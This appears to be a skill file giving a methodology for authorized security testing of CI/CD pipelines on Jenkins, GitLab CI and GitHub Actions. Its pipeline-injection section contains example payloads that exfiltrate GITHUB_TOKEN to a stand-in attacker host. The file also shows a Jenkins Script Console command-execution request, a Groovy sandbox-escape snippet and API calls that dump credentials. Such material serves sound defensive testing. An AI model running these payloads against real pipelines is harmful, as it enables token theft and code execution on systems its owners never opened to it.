---
name: ci-cd-security-testing-methodology
description: >
  CI/CD pipeline security testing for web applications: secret exposure in
  build logs, pipeline injection, artifact tampering, deployment credential
  theft, Jenkins/GitLab CI/GitHub Actions-specific tests. Use when testing
  CI/CD pipeline security for web application deployments.
---

# CI/CD Security Testing Methodology

## Purpose

Provide a structured methodology for testing CI/CD pipeline security in
the context of web application deployments. CI/CD pipelines are high-value
targets because they handle source code, secrets, build artifacts, and
deployment credentials. This skill covers secret exposure, pipeline
injection, artifact integrity, and platform-specific attacks for Jenkins,
GitLab CI, and GitHub Actions.

## Prerequisites

- Access to the CI/CD platform (with appropriate authorization)
- Understanding of the target pipeline architecture
- Access to source code repository (if testing pipeline injection)
- Knowledge of YAML/JSON pipeline configuration syntax
- cURL for API interaction with CI/CD platforms
- Written authorization explicitly covering CI/CD testing
- Understanding of container and cloud deployment patterns

## Core Workflow

### Phase 1 — Pipeline Architecture Mapping

Map the CI/CD infrastructure and identify attack surfaces.

```bash
# Identify CI/CD platform from repository configuration files
for config in .github/workflows/*.yml .gitlab-ci.yml Jenkinsfile \
  .circleci/config.yml .travis.yml bitbucket-pipelines.yml \
  azure-pipelines.yml .drone.yml; do
  if [ -f "$config" ]; then
    echo "FOUND: $config"
  fi
done

# Check for exposed CI/CD interfaces
for path in /jenkins /gitlab /drone /concourse /argo /tekton; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" "https://target.example$path" 2>/dev/null)
  [ "$CODE" != "404" ] && [ "$CODE" != "000" ] && echo "$CODE $path"
done

# Jenkins-specific endpoint discovery
for path in / /login /api/json /script /manage /computer \
  /credentials /configureSecurity /systemInfo /env; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" "https://jenkins.target.example$path" 2>/dev/null)
  [ "$CODE" != "404" ] && echo "Jenkins $CODE $path"
done

# GitLab-specific endpoint discovery
for path in /api/v4/projects /api/v4/groups /api/v4/users \
  /-/graphql-explorer /admin; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" "https://gitlab.target.example$path" 2>/dev/null)
  [ "$CODE" != "404" ] && echo "GitLab $CODE $path"
done

# Document pipeline architecture
echo "Pipeline Architecture Map:"
echo "  Source Code: [GitHub/GitLab/Bitbucket]"
echo "  CI/CD Platform: [Jenkins/GitLab CI/GitHub Actions/CircleCI]"
echo "  Build Environment: [Docker/VM/Cloud runners]"
echo "  Artifact Storage: [S3/Nexus/Artifactory/Container Registry]"
echo "  Deployment Target: [Kubernetes/ECS/VM/Serverless]"
echo "  Secret Management: [Vault/AWS SM/Azure KV/Platform native]"
```

### Phase 2 — Secret Exposure Testing

Search for secrets exposed in build configurations, logs, and artifacts.

```bash
# Search pipeline configuration for hardcoded secrets
grep -rn 'password\|secret\|token\|api_key\|apikey\|credential\|AWS_ACCESS\|PRIVATE_KEY' \
  .github/workflows/ .gitlab-ci.yml Jenkinsfile 2>/dev/null

# Check for secrets in environment variables (if accessible)
# GitHub Actions: check workflow files for env: blocks
grep -A5 'env:' .github/workflows/*.yml 2>/dev/null | \
  grep -iE 'password|secret|token|key'

# Check build logs for secret leakage
# Jenkins: curl https://jenkins.target.example/job/JOB_NAME/lastBuild/consoleText
# GitLab: curl https://gitlab.target.example/api/v4/projects/ID/jobs/JOB_ID/trace
# GitHub: gh run view --log RUN_ID

# Search for secrets in Docker images
# If container registry is accessible:
# docker pull registry.target.example/app:latest
# docker history registry.target.example/app:latest --no-trunc
# docker inspect registry.target.example/app:latest | jq '.[0].Config.Env'

# Check for .env files in repository
for branch in main master develop staging; do
  git show "$branch:.env" 2>/dev/null && echo "FOUND .env on $branch"
  git show "$branch:.env.production" 2>/dev/null && echo "FOUND .env.production on $branch"
done

# Search git history for accidentally committed secrets
git log --all --diff-filter=D --name-only -- '*.env' '*.pem' '*.key' 'credentials*'
git log --all -p -- '*.env' 2>/dev/null | grep -iE 'password|secret|token|key' | head -20

# Check for secrets in build artifacts
# Download and inspect deployed JavaScript bundles
curl -s https://target.example/static/js/main.js | \
  grep -oP '(API_KEY|SECRET|TOKEN|PASSWORD|PRIVATE_KEY)\s*[:=]\s*["\x27][^"\x27]+' | head -20

# Check for secrets in Terraform/CloudFormation state
# If state files are accessible:
# terraform state pull | grep -i secret
# Check S3 bucket for state files:
# aws s3 ls s3://terraform-state-bucket/ 2>/dev/null
```

### Phase 3 — Pipeline Injection Attacks

Test for code injection into the CI/CD pipeline.

```bash
# GitHub Actions: Test for injection via pull request title/body
# Vulnerable pattern in workflow:
# run: echo "PR title: ${{ github.event.pull_request.title }}"
# Payload in PR title: "; curl attacker.example/steal?token=$GITHUB_TOKEN #

# GitHub Actions: Test for injection via branch name
# Create branch with injection payload:
# git checkout -b "test; curl attacker.example/exfil"

# GitHub Actions: Test for injection via commit message
# Vulnerable pattern: ${{ github.event.head_commit.message }}
# git commit --allow-empty -m '"; curl attacker.example/steal #'

# GitLab CI: Test for injection via CI/CD variables
# Check if variables are exposed to forked MR pipelines
# Create a merge request from a fork with modified .gitlab-ci.yml

# Jenkins: Test for Script Console access
curl -s -X POST "https://jenkins.target.example/script" \
  -u "username:api_token" \
  --data-urlencode 'script=println "whoami".execute().text'

# Jenkins: Test for Groovy sandbox escape
# If Groovy scripts are used in pipeline:
# @Grab(group='commons-io', module='commons-io', version='2.4')
# import org.apache.commons.io.IOUtils
# println IOUtils.toString(Runtime.getRuntime().exec("id").getInputStream())

# Test for shared runner poisoning (GitLab/GitHub)
# If runners are shared between projects:
# Malicious project on shared runner can:
# - Read /proc/*/environ for secrets from other builds
# - Access Docker socket if available
# - Read filesystem artifacts from concurrent builds

# Test for Dockerfile injection
# If Dockerfile uses ARG for secrets:
# ARG DB_PASSWORD
# Secrets in ARG are visible in image history
# docker history image:tag --no-trunc | grep ARG
```

### Phase 4 — Artifact Integrity Testing

Test build artifact storage and deployment integrity.

```bash
# Check artifact storage access controls
# S3 bucket for artifacts
aws s3 ls s3://target-artifacts/ 2>/dev/null
aws s3 cp s3://target-artifacts/latest/app.zip . 2>/dev/null

# Container registry access
# Check for unauthenticated access
curl -s https://registry.target.example/v2/_catalog | jq .
curl -s https://registry.target.example/v2/app/tags/list | jq .

# Check for signed artifacts
# Docker Content Trust / Cosign signatures
# cosign verify --key cosign.pub registry.target.example/app:latest

# Check for artifact tampering opportunities
# If artifact storage allows writes:
# Upload modified artifact to the same path
# Check if deployment picks up the modified artifact

# Check npm/pip package integrity
# If publishing to private registry:
# Can unauthorized users publish packages?
# Are package checksums verified during installation?

# Check for dependency confusion
# If using private package names:
# Can the same package name be registered on public registry?
# Does the build system prefer public over private?

# Test deployment pipeline integrity
# Check if deployment requires approval
# Check if deployment can be triggered by unauthorized users
# Check if deployment artifacts are verified before deployment

# Check for image tag mutability
# Can :latest tag be overwritten?
# Are immutable tags used for production deployments?
curl -s https://registry.target.example/v2/app/manifests/latest | \
  jq '.config.digest'
# Compare digest before and after potential tampering
```

### Phase 5 — GitHub Actions Security Testing

Test GitHub Actions-specific attack vectors.

```yaml
# Vulnerable workflow patterns to look for:

# 1. Injection via github context
# VULNERABLE:
# run: echo "${{ github.event.issue.title }}"
# SAFE:
# run: echo "$TITLE"
# env:
#   TITLE: ${{ github.event.issue.title }}

# 2. pull_request_target with checkout of PR code
# VULNERABLE: runs with base repo secrets but checks out PR code
# on: pull_request_target
# steps:
#   - uses: actions/checkout@v4
#     with:
#       ref: ${{ github.event.pull_request.head.sha }}

# 3. Excessive GITHUB_TOKEN permissions
# Check for: permissions: write-all
# Or missing permissions: block (defaults to write)

# 4. Unpinned action versions
# VULNERABLE: uses: actions/checkout@main
# SAFE: uses: actions/checkout@abcdef1234567890  (SHA pinned)

# 5. Self-hosted runner risks
# Self-hosted runners persist between jobs
# Previous job secrets may remain in environment
# Docker socket access may be available
```

```bash
# Check GitHub Actions workflow files
for workflow in .github/workflows/*.yml; do
  echo "=== $workflow ==="
  # Check for injection sinks
  grep -n '\${{.*github\.event' "$workflow" 2>/dev/null
  # Check for pull_request_target
  grep -n 'pull_request_target' "$workflow" 2>/dev/null
  # Check for unpinned actions
  grep -n 'uses:.*@\(main\|master\|v[0-9]\)' "$workflow" 2>/dev/null
  # Check for overly permissive tokens
  grep -n 'permissions:' "$workflow" 2>/dev/null
  # Check for secrets in run commands
  grep -n '\${{ secrets\.' "$workflow" 2>/dev/null
done

# Check GitHub API for exposed secrets indicators
gh api repos/owner/repo/actions/secrets --jq '.secrets[].name' 2>/dev/null

# Check for workflow dispatch with inputs
grep -A10 'workflow_dispatch' .github/workflows/*.yml 2>/dev/null
```

### Phase 6 — Jenkins and GitLab CI Security Testing

Test Jenkins and GitLab CI-specific vulnerabilities.

```bash
# === Jenkins Testing ===

# Check for unauthenticated access
curl -s https://jenkins.target.example/api/json | jq '.jobs[].name' 2>/dev/null

# Check for Script Console access (critical)
curl -s https://jenkins.target.example/script -o /dev/null -w "%{http_code}"

# List credentials (if authenticated)
curl -s https://jenkins.target.example/credentials/api/json?depth=2 \
  -u "user:token" | jq '.stores[].domains[].credentials[].id' 2>/dev/null

# Check for exposed build parameters with secrets
curl -s "https://jenkins.target.example/job/deploy/api/json?tree=property[parameterDefinitions[*]]" \
  -u "user:token" | jq . 2>/dev/null

# Check for Jenkins CLI access
java -jar jenkins-cli.jar -s https://jenkins.target.example/ who-am-i 2>/dev/null

# === GitLab CI Testing ===

# List project CI/CD variables (if authorized)
curl -s -H "PRIVATE-TOKEN: $GITLAB_TOKEN" \
  "https://gitlab.target.example/api/v4/projects/1/variables" | jq .

# List group-level variables
curl -s -H "PRIVATE-TOKEN: $GITLAB_TOKEN" \
  "https://gitlab.target.example/api/v4/groups/1/variables" | jq .

# Check for unprotected variables (accessible from any branch)
curl -s -H "PRIVATE-TOKEN: $GITLAB_TOKEN" \
  "https://gitlab.target.example/api/v4/projects/1/variables" | \
  jq '.[] | select(.protected == false) | .key'

# Check for shared runners
curl -s -H "PRIVATE-TOKEN: $GITLAB_TOKEN" \
  "https://gitlab.target.example/api/v4/runners?type=shared" | jq '.[].description'

# Check for exposed artifacts
curl -s -H "PRIVATE-TOKEN: $GITLAB_TOKEN" \
  "https://gitlab.target.example/api/v4/projects/1/jobs/artifacts/main/download?job=build" \
  -o artifacts.zip 2>/dev/null

# Test for pipeline trigger token exposure
curl -s -H "PRIVATE-TOKEN: $GITLAB_TOKEN" \
  "https://gitlab.target.example/api/v4/projects/1/triggers" | jq .
```

### Phase 7 — Reporting and Remediation

Document CI/CD security findings with clear impact and remediation.

```
Finding Categories:

Critical:
  - Exposed secrets in build logs or artifacts
  - Script Console access without authentication (Jenkins)
  - Pipeline injection leading to code execution
  - Deployment credential theft
  - Container registry write access without authentication

High:
  - Unprotected CI/CD variables accessible from forks
  - Self-hosted runner without isolation
  - Unpinned third-party actions/plugins
  - Artifact storage without access controls
  - Dependency confusion vulnerability

Medium:
  - Overly permissive GITHUB_TOKEN permissions
  - Shared runners without project isolation
  - Missing artifact signing/verification
  - Build logs with verbose output (debug mode)
  - Missing branch protection on deployment branches

Low:
  - Unpinned action versions (using tags vs SHA)
  - Missing OIDC for cloud authentication (using static keys)
  - Excessive pipeline permissions
  - Missing pipeline approval gates
```

## Quick Reference

| Attack Surface        | Platform         | Key Test                           |
|-----------------------|------------------|------------------------------------|
| Secret Exposure       | All              | Search logs, configs, artifacts    |
| Pipeline Injection    | GitHub Actions   | Context injection in run: steps    |
| Script Console        | Jenkins          | /script endpoint access            |
| Variable Leakage      | GitLab CI        | Unprotected variables on forks     |
| Artifact Tampering    | All              | Registry/storage write access      |
| Runner Compromise     | GitLab/GitHub    | Shared runner isolation gaps       |
| Dependency Confusion  | All              | Private package name on public reg |
| Credential Theft      | All              | Environment variable extraction    |
| Image Tampering       | Container-based  | Unsigned/mutable image tags        |
| Trigger Abuse         | GitLab CI        | Exposed trigger tokens             |

## Constraints

- CI/CD testing requires careful coordination to avoid disrupting deployments
- Pipeline injection tests may trigger actual deployments — use non-production environments
- Secret exposure findings must be handled with extreme care — report immediately
- Do not extract or store actual secrets discovered during testing
- Self-hosted runner testing may impact other projects sharing the runner
- Container registry testing should not push malicious images to production tags
- Jenkins Script Console access is equivalent to full server compromise — handle accordingly
- GitLab variable testing from forks requires a fork of the repository
- GitHub Actions testing with pull_request_target is high-risk — coordinate with the team
- Always clean up test branches, artifacts, and pipeline runs after testing
